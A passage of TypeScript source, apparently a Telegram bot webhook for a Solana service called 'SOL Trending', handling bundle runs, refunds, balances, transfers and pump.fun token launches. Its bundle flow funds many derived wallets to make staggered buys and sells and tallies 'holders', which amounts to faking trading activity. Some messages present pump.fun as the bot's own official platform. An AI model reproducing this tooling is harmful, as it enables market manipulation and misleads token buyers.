                      text:
                        `🚀 Executing Bundle…\n\n` +
                        `👛 Wallets: ${session.wallet_count}\n` +
                        `💰 Funding: ${target.toFixed(4)} SOL\n` +
                        `🪙 Token: <code>${escapeHtml(session.token_mint)}</code>\n\n` +
                        `<i>Funding bundle wallets and executing staggered buys and sells. This runs on-chain and may take several minutes.</i>`,
                      reply_markup: {
                        inline_keyboard: [[{ text: '🛑 Stop Bundle', callback_data: 'bundle_stop' }]],
                      },
                    });
                    const workingId = working?.result?.message_id as number | undefined;
                    let lastUpdate = 0;
                    const bundleUserId = uid;
                    try {
                      const result = await executeBundle({
                        mnemonic: session.mnemonic,
                        count: session.wallet_count,
                        mint: session.token_mint,
                        totalSol: target,
                        main: keypair,
                        // Polled while the run is active so a Stop press (handled
                        // by a parallel webhook invocation) halts the wallets.
                        getStopCount: async () => {
                          const fresh = await getBundleSession(bundleUserId);
                          if (!fresh) return 0;
                          const parsed = parseBundleStatus(fresh.status);
                          if (parsed.state !== 'stopped') return 0;
                          return parsed.stoppedCount === 'all' ? fresh.wallet_count : parsed.stoppedCount;
                        },
                        onProgress: async (line) => {
                          const now = Date.now();
                          if (workingId && now - lastUpdate > 4000) {
                            lastUpdate = now;
                            await editOrSend(chatId!, workingId, `🚀 Executing Bundle…\n\n${escapeHtml(line)}`, {
                              inline_keyboard: [[{ text: '🛑 Stop Bundle', callback_data: 'bundle_stop' }]],
                            });
                          }
                        },
                      });
                      const summary =
                        `✅ Bundle Complete\n\n` +
                        `🪙 Token: <code>${escapeHtml(session.token_mint)}</code>\n` +
                        `👛 Wallets: ${session.wallet_count}\n` +
                        `💰 Funded: ${target.toFixed(4)} SOL\n` +
                        `💸 SOL Trending Fee: ${BUNDLE_FEE_PCT}%\n\n` +
                        `📈 Buys: ${result.buys}\n` +
                        `📉 Sells: ${result.sells}\n` +
                        `💎 Holders: ${result.holds}\n` +
                        `🛑 Stopped: ${result.stopped}\n` +
                        `⚠️ Errors: ${result.errors}`;
                      // Persist the finished state unless the user stopped the
                      // bundle mid-run (which we must not overwrite).
                      const finalSession = await getBundleSession(bundleUserId);
                      const finalParsed = finalSession ? parseBundleStatus(finalSession.status) : null;
                      if (!finalParsed || finalParsed.state !== 'stopped') {
                        await saveBundleSession({
                          telegramUserId: bundleUserId,
                          mnemonic: session.mnemonic,
                          walletCount: session.wallet_count,
                          tierId: session.tier_id,
                          minSol: session.min_sol,
                          targetSol: session.target_sol ?? session.min_sol,
                          tokenMint: session.token_mint,
                          addresses: session.addresses,
                          status: 'executed',
                        });
                      }
                      await editOrSend(chatId!, workingId, summary, bundleControlsKeyboard());
                    } catch (e) {
                      console.error('bundle execute error:', e);
                      await editOrSend(
                        chatId!,
                        workingId,
                        `❌ Bundle Failed\n\nSomething went wrong while executing the bundle. Please try again in a moment.`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    }
                  }
                }
              }
            } else if (data === 'bundle_stop') {
              // Offer Stop All vs Custom.
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                if (!session || !session.addresses.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ No Bundle Found\n\nStart a bundle from 🧩 Bundle on the main menu first.`,
                  });
                } else {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🛑 Stop Bundle\n\n` +
                      `Choose how many of your ${session.wallet_count} bundle wallets should stop buying and selling.\n\n` +
                      `• Stop All — every wallet halts.\n` +
                      `• Custom — enter how many wallets to halt; the remaining wallets keep bundling.\n\n` +
                      `Stopped wallets keep holding the token until you refund.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '🛑 Stop All', callback_data: 'bundle_stop_all' }],
                        [{ text: '🎯 Custom', callback_data: 'bundle_stop_custom' }],
                        [{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }],
                      ],
                    },
                  });
                }
              }
            } else if (data === 'bundle_stop_all') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                if (!session) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ No Bundle Found\n\nStart a bundle from 🧩 Bundle on the main menu first.`,
                  });
                } else {
                  await saveBundleSession({ ...bundleSessionFields(session), status: 'stopped:all' });
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🛑 Bundle Stopped\n\n` +
                      `All ${session.wallet_count} bundle wallets have stopped buying and selling. ` +
                      `They still hold their tokens — press 💸 Refund SOL when you are ready to sweep the SOL back to your funding wallet.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💸 Refund SOL', callback_data: 'bundle_refund' }],
                        [{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }],
                      ],
                    },
                  });
                }
              }
            } else if (data === 'bundle_stop_custom') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                if (!session) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ No Bundle Found\n\nStart a bundle from 🧩 Bundle on the main menu first.`,
                  });
                } else {
                  await setUserState(uid, 'AWAIT_BUNDLE_STOP_COUNT');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🎯 Custom Stop\n\n` +
                      `How many of your ${session.wallet_count} bundle wallets should stop buying and selling?\n\n` +
                      `Enter a whole number between 1 and ${session.wallet_count}. The remaining wallets keep bundling.\n\n` +
                      `Send /cancel to abort.`,
                  });
                }
              }
            } else if (data === 'bundle_refund') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                const wallets = await getUserWallets(uid);
                if (!session || !session.addresses.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ No Bundle Found\n\nThere is no bundle to refund.`,
                  });
                } else if (!wallets.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `❌ No Funding Wallet\n\nConnect the wallet that funded this bundle to receive the refund.`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }]],
                    },
                  });
                } else {
                  const fundingAddress = wallets[0].address;
                  const keypair = await getWalletKeypair(uid, fundingAddress);
                  if (!keypair) {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text: `❌ Funding Wallet Unavailable\n\nSOL Trending could not load the signing key for your funding wallet. Re-import the wallet and try again.`,
                    });
                  } else {
                    const working = await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `💸 Refunding Bundle…\n\n` +
                        `Selling any remaining tokens and sweeping SOL from ${session.addresses.length} wallets back to <code>${escapeHtml(shortAddr(fundingAddress))}</code>.\n\n` +
                        `<i>This runs on-chain and may take several minutes.</i>`,
                    });
                    const workingId = working?.result?.message_id as number | undefined;
                    let lastUpdate = 0;
                    try {
                      const res = await refundBundle({
                        mnemonic: session.mnemonic,
                        addresses: session.addresses,
                        main: keypair,
                        mint: session.token_mint,
                        onProgress: async (line) => {
                          const now = Date.now();
                          if (workingId && now - lastUpdate > 4000) {
                            lastUpdate = now;
                            await editOrSend(chatId!, workingId, `💸 Refunding Bundle…\n\n${escapeHtml(line)}`);
                          }
                        },
                      });
                      await saveBundleSession({ ...bundleSessionFields(session), status: 'refunded' });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `✅ Refund Complete\n\n` +
                          `👛 Wallets Swept: ${res.walletsRefunded}\n` +
                          `🪙 Tokens Sold: ${res.soldWallets} wallet(s)\n` +
                          `💰 Refunded: ${res.refundedSol.toFixed(4)} SOL\n` +
                          (res.failed ? `⚠️ Skipped: ${res.failed} wallet(s)\n` : '') +
                          `\nThe refunded SOL is now in your funding wallet <code>${escapeHtml(shortAddr(fundingAddress))}</code>.`,
                        { inline_keyboard: [[{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }]] },
                      );
                    } catch (e) {
                      console.error('bundle refund error:', e);
                      await editOrSend(
                        chatId!,
                        workingId,
                        `❌ Refund Failed\n\nSomething went wrong while refunding. Please try again in a moment.`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    }
                  }
                }
              }
            } else if (data === 'bal_overview') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const wallets = await getUserWallets(uid);
                if (!wallets.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `📊 Balance Overview\n\n` +
                      `You don't have any wallets connected yet. Generate or import a wallet from 💰 Wallet Management to see your holdings.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                        [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                      ],
                    },
                  });
                } else {
                  const bals = await Promise.all(
                    wallets.map((w) => getWalletBalances(w.address).catch(() => null)),
                  );
                  const buttons = wallets.map((w, i) => {
                    const b = bals[i];
                    const sol = b?.ok ? `${b.solBalance.toFixed(4)} SOL` : 'unavailable';
                    const n = b?.ok ? b.tokens.length : 0;
                    const tokenNote = n ? ` · ${n} token${n > 1 ? 's' : ''}` : '';
                    return [{
                      text: `Wallet ${i + 1}  ${shortAddr(w.address)}  (${sol}${tokenNote})`,
                      callback_data: `bal_wallet|${w.address}`,
                    }];
                  });
                  buttons.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    text: `📊 Balance Overview\n\nSelect a wallet below to see its SOL balance, the tokens it holds (name and supply) and rewards:`,
                    reply_markup: { inline_keyboard: buttons },
                  });
                }
              }
            } else if (data.startsWith('bal_wallet|')) {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const address = data.slice('bal_wallet|'.length);
              if (uid) {
                const loading = await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `📊 Loading portfolio for <code>${escapeHtml(shortAddr(address))}</code>…`,
                });
                const loadingId = loading?.result?.message_id as number | undefined;
                try {
                  const result = await getWalletBalances(address);
                  const tokens = result.tokens.slice(0, 20);
                  const priced = await Promise.all(
                    tokens.map(async (t) => {
                      const [priceSol, info] = await Promise.all([
                        getTokenPriceSol(t.mint),
                        fetchTokenInfo(t.mint).catch(() => null),
                      ]);
                      return {
                        ...t,
                        name: info?.name ?? t.symbol,
                        priceSol,
                        valueSol: priceSol != null ? priceSol * t.amount : null,
                      };
                    }),
                  );
                  const creatorRewards = await getCreatorRewardsSol(address);
                  let body =
                    `📊 Balance Overview\n\n` +
                    `📍 Wallet: <code>${escapeHtml(address)}</code>\n` +
                    `💠 SOL Balance: ${result.solBalance.toFixed(4)} SOL\n\n` +
                    `🪙 Token Holdings:\n`;
                  if (!result.ok) {
                    body += `  • ⚠️ Token lookup unavailable right now (RPC busy). Reopen this wallet in a moment to retry.\n`;
                  } else if (!priced.length) {
                    body += `  • No SPL tokens detected in this wallet.\n`;
                  } else {
                    body += priced
                      .map((t) => {
                        const value = t.valueSol != null ? `${t.valueSol.toFixed(4)} SOL` : 'unavailable';
                        const price = t.priceSol != null ? `${t.priceSol.toFixed(8)} SOL` : 'unavailable';
                        return (
                          `  • ${escapeHtml(t.name)} (${escapeHtml(t.symbol)})\n` +
                          `     Supply Held: ${t.amount}\n` +
                          `     Token Value: ${price}\n` +
                          `     Holding Value: ${value}`
                        );
                      })
                      .join('\n');
                    if (result.truncated) body += `\n  • <i>…plus additional tokens not displayed</i>`;
                  }
                  body +=
                    `\n\n🏆 Creators Rewards:\n` +
                    `  • ${creatorRewards.toFixed(4)} SOL\n\n` +
                    `🎁 Account Rewards:\n` +
                    `  • 0.0000 SOL`;
                  await editOrSend(chatId!, loadingId, body, {
                    inline_keyboard: [
                      [{ text: '🔙 Back to Wallets', callback_data: 'bal_overview' }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  });
                } catch (e) {
                  console.error('bal_wallet error:', e);
                  await editOrSend(
                    chatId!,
                    loadingId,
                    `❌ Couldn't load this wallet's portfolio. Please try again in a moment.`,
                  );
                }
              }
            } else if (data === 'withdraw_sol') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!uid) {
                // no-op
              } else if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `❌ No Wallets Connected\n\n` +
                    `You don't have any wallets linked to SOL Trending yet. Please generate or import a wallet from 💰 Wallet Management before sending funds.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `💰 Send SOL\n\n` +
                    `Select the connected wallet you want to send funds from. A wallet is either generated by SOL Trending (⚙️) or imported by you (🔑).`,
                  reply_markup: sendWalletKeyboard(wallets),
                });
              }
            } else if (data.startsWith('sendwal|')) {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const addr = data.slice('sendwal|'.length);
              if (uid) {
                const wallets = await getUserWallets(uid);
                const source = wallets.find((w) => w.address === addr);
                if (!source) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Wallet Not Found\n\nThat wallet is not connected to your account. Please tap 💰 Send SOL again from the main menu.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else {
                  await setUserState(uid, `SEND_ADDR|${source.address}`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💰 Send SOL\n\n` +
                      `From wallet: <code>${escapeHtml(shortAddr(source.address))}</code>\n\n` +
                      `Send the Solana wallet address you want to send to. The bot will verify it, then let you choose to send SOL or a token.\n\n` +
                      `<i>Double-check the address: transfers on Solana are irreversible.</i>\n\n` +
                      `Send /cancel to abort.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                }
              }
            } else if (data === 'sendsol') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const state = await getUserState(uid);
                const parts = state?.startsWith('SEND_DEST|') ? splitState(state, 'SEND_DEST|') : null;
                const [src, dest] = parts ?? [];
                if (!src || !dest) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nPlease start again from 💰 Send SOL on the main menu.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else {
                  await setUserState(uid, `SEND_AMT_SOL|${src}|${dest}`);
                  const bal = await getWalletBalances(src).catch(() => null);
                  const balLine = bal?.ok ? `Available: <b>${bal.solBalance} SOL</b>\n` : '';
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💠 Send SOL\n\n` +
                      `From: <code>${escapeHtml(shortAddr(src))}</code>\n` +
                      `To: <code>${escapeHtml(dest)}</code>\n` +
                      balLine +
                      `\nEnter the amount of SOL you want to send (for example <code>0.5</code>).\n\n` +
                      `Send /cancel to abort.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                }
              }
            } else if (data === 'sendtok') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const state = await getUserState(uid);
                const parts = state?.startsWith('SEND_DEST|') ? splitState(state, 'SEND_DEST|') : null;
                const [src, dest] = parts ?? [];
                if (!src || !dest) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nPlease start again from 💰 Send SOL on the main menu.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else {
                  const bal = await getWalletBalances(src).catch(() => null);
                  if (!bal || !bal.ok) {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text: `⚠️ Balance Unavailable\n\nSOL Trending could not read this wallet's tokens right now — this is usually a brief network delay. Please try again in a moment.`,
                      reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                    });
                  } else if (!bal.tokens.length) {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text: `🪙 Send Token(s)\n\nThis wallet holds no SPL tokens to send — only SOL. Tap 💠 Send SOL instead.`,
                      reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                    });
                  } else {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `🪙 Send Token(s)\n\n` +
                        `From: <code>${escapeHtml(shortAddr(src))}</code>\n` +
                        `To: <code>${escapeHtml(dest)}</code>\n\n` +
                        `Select the token you want to send:`,
                      reply_markup: sendTokenKeyboard(bal.tokens.slice(0, 20)),
                    });
                  }
                }
              }
            } else if (data.startsWith('sendtoken|')) {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const mint = data.slice('sendtoken|'.length);
              if (uid) {
                const state = await getUserState(uid);
                const parts = state?.startsWith('SEND_DEST|') ? splitState(state, 'SEND_DEST|') : null;
                const [src, dest] = parts ?? [];
                if (!src || !dest) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nPlease start again from 💰 Send SOL on the main menu.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else {
                  const symbol = await resolveSymbol(mint);
                  const bal = await getWalletBalances(src).catch(() => null);
                  const held = bal?.ok ? bal.tokens.find((t) => t.mint === mint)?.amount : undefined;
                  await setUserState(uid, `SEND_AMT_TOK|${src}|${dest}|${mint}`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🪙 Send ${escapeHtml(symbol)}\n\n` +
                      `From: <code>${escapeHtml(shortAddr(src))}</code>\n` +
                      `To: <code>${escapeHtml(dest)}</code>\n` +
                      (held != null ? `Available: <b>${held} ${escapeHtml(symbol)}</b>\n` : '') +
                      `\nEnter the amount of ${escapeHtml(symbol)} you want to send.\n\n` +
                      `Send /cancel to abort.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                }
              }
            } else if (data === 'sendyes') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const state = await getUserState(uid);
                const parts = state?.startsWith('SEND_CONFIRM|') ? splitState(state, 'SEND_CONFIRM|') : null;
                const [src, dest, asset, amtStr] = parts ?? [];
                const amount = amtStr ? Number(amtStr) : NaN;
                if (!src || !dest || !asset || !Number.isFinite(amount) || amount <= 0) {
                  await clearUserState(uid);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nPlease start again from 💰 Send SOL on the main menu.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else {
                  const keypair = await getWalletKeypair(uid, src);
                  if (!keypair) {
                    await clearUserState(uid);
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `❌ Wallet Unavailable\n\nSOL Trending could not load the signing key for your wallet <code>${escapeHtml(shortAddr(src))}</code>. ` +
                        `Please re-import or regenerate the wallet and try again.`,
                      reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                    });
                  } else {
                    const label = asset === 'sol' ? 'SOL' : await resolveSymbol(asset);
                    const working = await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `⏳ Sending…\n\n` +
                        `Amount: <b>${amount} ${escapeHtml(label)}</b>\n` +
                        `From: <code>${escapeHtml(shortAddr(src))}</code>\n` +
                        `To: <code>${escapeHtml(shortAddr(dest))}</code>\n\n` +
                        `<i>Broadcasting the transaction to Solana.</i>`,
                    });
                    const workingId = working?.result?.message_id as number | undefined;
                    try {
                      const signature = await transferPartial({ keypair, dest, asset, amount });
                      await clearUserState(uid);
                      await editOrSend(
                        chatId!,
                        workingId,
                        `✅ Transaction Successful\n\n` +
                          `Your transfer has been confirmed on Solana.\n\n` +
                          `Amount sent: <b>${amount} ${escapeHtml(label)}</b>\n` +
                          `To: <code>${escapeHtml(dest)}</code>\n` +
                          `🔗 Signature: <code>${escapeHtml(signature)}</code>\n\n` +
                          `<i>The asset was sent from your connected wallet. It may take a moment to reflect in the destination wallet.</i>`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                      );
                    } catch (e) {
                      console.error('send send error:', e);
                      await clearUserState(uid);
                      await editOrSend(
                        chatId!,
                        workingId,
                        `❌ Transaction Failed\n\n` +
                          `Your transfer could not be completed and no funds were sent.\n\n` +
                          `Reason: ${escapeHtml(describeTxError(e))}`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                      );
                    }
                  }
                }
              }
            } else if (data === 'sendno') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                await clearUserState(uid);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `❌ Send Cancelled\n\nNo funds were sent. Send /start to return to the main menu.`,
                  reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                });
              }
            } else if (data === 'receive') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!uid) {
                // no-op
              } else if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `❌ No Wallets Connected\n\n` +
                    `You don't have any wallets linked to SOL Trending yet. Please generate or import a wallet from 💰 Wallet Management.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else {
                // List each connected wallet address with its live balances. Wallets
                // and tokens are capped so the reply stays fast and readable.
                const blocks: string[] = [
                  `📥 Receive\n\nThese are the wallet addresses linked to your SOL Trending account. Share an address to receive SOL or tokens, or import it into any Solana wallet.`,
                ];
                for (const w of wallets.slice(0, 5)) {
                  const bal = await getWalletBalances(w.address).catch(() => null);
                  let body = `<code>${escapeHtml(w.address)}</code>`;
                  if (bal?.ok) {
                    body += `\n💠 SOL: ${bal.solBalance}`;
                    if (bal.tokens.length) {
                      body +=
                        `\n🪙 Tokens:\n` +
                        bal.tokens.slice(0, 10).map((t) => `  • ${escapeHtml(t.symbol)} — ${t.amount}`).join('\n');
                      if (bal.truncated) body += `\n  • <i>…plus additional tokens</i>`;
                    } else {
                      body += `\n🪙 Tokens: none`;
                    }
                  } else {
                    body += `\n⚠️ <i>Balance temporarily unavailable — try again in a moment.</i>`;
                  }
                  blocks.push(body);
                }
                if (wallets.length > 5) {
                  blocks.push(`<i>…and ${wallets.length - 5} more wallet(s). Manage them from 💰 Wallet Management.</i>`);
                }
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text: blocks.join('\n\n'),
                  reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                });
              }
            } else {
              await ackCallback(cq.id);
            }
          } else if (update.message?.photo) {
            const photoChatId: number = update.message.chat.id;
            const photoUserId = update.message.from?.id;
            if (photoUserId) {
              const state = await getUserState(photoUserId);
              if (state?.startsWith('CREATE_IMAGE|')) {
                let draft: { wallet: string; name: string; symbol: string; description: string } | null = null;
                try { draft = JSON.parse(state.slice('CREATE_IMAGE|'.length)); } catch {}
                if (draft) {
                  const photos = update.message.photo as Array<{ file_id: string }>;
                  const best = photos[photos.length - 1];
                  const working = await tg('sendMessage', {
                    chat_id: photoChatId,
                    parse_mode: 'HTML',
                    text:
                      `⏳ Launching Your Token…\n\n` +
                      `🏷️ ${escapeHtml(draft.name)} (${escapeHtml(draft.symbol)})\n\n` +
                      `<i>Uploading artwork, publishing metadata and broadcasting the create transaction to Solana. This can take a few moments.</i>`,
                  });
                  const workingId = working?.result?.message_id as number | undefined;
                  try {
                    const bytes = await downloadTelegramFile(best.file_id, activeBotToken());
                    if (!bytes) throw new Error('Could not download the artwork from Telegram.');
                    const image = await uploadTokenImage(bytes, 'png');
                    if (!image.url) throw new Error(image.error || 'Could not upload the artwork.');
                    const meta = await uploadTokenMetadata({
                      name: draft.name,
                      symbol: draft.symbol,
                      description: draft.description,
                      imageUrl: image.url,
                    });
                    if (!meta.url) throw new Error(meta.error || 'Could not publish the token metadata.');
                    const kp = await getWalletKeypair(photoUserId, draft.wallet);
                    if (!kp) throw new Error('Could not access the signing key for your wallet.');
                    const result = await createPumpToken({
                      payer: kp,
                      name: draft.name,
                      symbol: draft.symbol,
                      uri: meta.url,
                    });
                    await recordCreatedToken({
                      telegramUserId: photoUserId,
                      walletAddress: draft.wallet,
                      mint: result.mint,
                      name: draft.name,
                      symbol: draft.symbol,
                    });
                    await clearUserState(photoUserId);
                    await editOrSend(
                      photoChatId,
                      workingId,
                      `✅ Token Created on SOL Trending\n\n` +
                        `🎉 Your token is now live on the SOL Trending bonding curve.\n\n` +
                        `🏷️ Name: ${escapeHtml(draft.name)}\n` +
                        `🔤 Symbol: ${escapeHtml(draft.symbol)}\n` +
                        `📍 Mint: <code>${escapeHtml(result.mint)}</code>\n` +
                        `👛 Creator: ${shortAddr(draft.wallet)}\n\n` +
                        `<i>It can take a minute for SOL Trending and block explorers to index the new coin.</i>`,
                      {
                        inline_keyboard: [
                          [{ text: '📈 View on SOL Trending', url: `https://pump.fun/coin/${result.mint}` }],
                          [{ text: '🔎 View on Solscan', url: `https://solscan.io/token/${result.mint}` }],
                          [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                        ],
                      },
                    );
                  } catch (e) {
                    const msg = (e as Error)?.message ?? 'Unknown error';
                    await clearUserState(photoUserId);
                    await editOrSend(
                      photoChatId,
                      workingId,
                      `❌ Token Creation Failed\n\n` +
                        `The token could not be launched.\n\n` +
                        `<i>${escapeHtml(msg.slice(0, 220))}</i>\n\n` +
                        `No token was created. Please check that the wallet holds enough SOL, then try again below.\n\n` +
                        `If the problem persists, you can create the token directly on the official SOL Trending platform: https://pump.fun/`,
                      {
                        inline_keyboard: [
                          [{ text: '🔁 Try Again', callback_data: 'create_token' }],
                          [{ text: '🌐 Create on SOL Trending', url: 'https://pump.fun/' }],
                          [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                        ],
                      },
                    );
                  }
                }
              }
            }
          }
        } catch (e) {
          console.error('Webhook handler error:', e);
          // If a button handler threw, still answer the tap. Then tell the user in
          // whichever chat the update came from — callback OR text — so a failure
          // never leaves the user staring at silence. This is the "bot stopped
          // responding" symptom, and now there is always a visible outcome.
          if (cbCq?.id) {
            try {
              await ackCallback(cbCq.id);
            } catch {}
          }
          const failChat = cbCq?.message?.chat?.id ?? textChatId;
          if (failChat) {
            try {
              await tg('sendMessage', {
                chat_id: failChat,
                parse_mode: 'HTML',
                text:
                  `⚠️ Something Went Wrong\n\n` +
                  `SOL Trending could not complete that action right now. Please try again in a moment.`,
              });
            } catch {}
          }
          // Reply 200 even on failure. A non-2xx tells Telegram "delivery failed",
          // which makes it redeliver the very same update — the exact chain that
          // produced duplicate wallets and duplicate replies. Answering 200 stops
          // the retry; genuine problems are already logged above.
          return Response.json({ ok: false });
        } finally {
          if (auditPromise) await auditPromise;
        }

        return Response.json({ ok: true });
      },
    },
  },
});
